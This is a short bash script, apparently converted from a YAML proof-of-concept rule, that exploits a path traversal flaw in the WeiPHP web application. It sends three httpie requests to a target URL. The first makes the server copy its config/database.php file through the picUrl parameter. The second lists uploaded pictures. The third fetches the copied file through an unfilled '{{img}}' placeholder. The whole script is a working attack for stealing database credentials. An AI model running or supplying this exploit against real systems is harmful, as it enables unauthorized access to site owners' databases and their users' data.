#!/bin/bash
# Converted from pocs\weiphp-path-traversal.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/public/index.php/material/Material/_download_imgage?media_id=1&picUrl=./../config/database.php" "\"1\":1
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/public/index.php/home/file/user_pics"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe GET "$1/public/uploads/picture/{{img}}"
